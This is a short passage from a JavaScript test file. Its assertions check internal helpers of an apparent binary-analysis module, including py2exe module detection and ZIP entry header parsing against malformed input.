  assert.equal(RenderRoute._py2exeModulesIn(z, { packer: 'py2exe', script: { offset: 0, size: 1 }, zipPath: '', python: '3.7', scripts: [{ own: true, imports }] }), false);
  assert.ok(tried <= 4 * 402, String(tried));
  assert.equal(RenderRoute._zipEntryHead(Buffer.alloc(64, 0xFF), { method: 8, flags: 0, dataStart: 0, dataEnd: 64 }, 64), null);
});
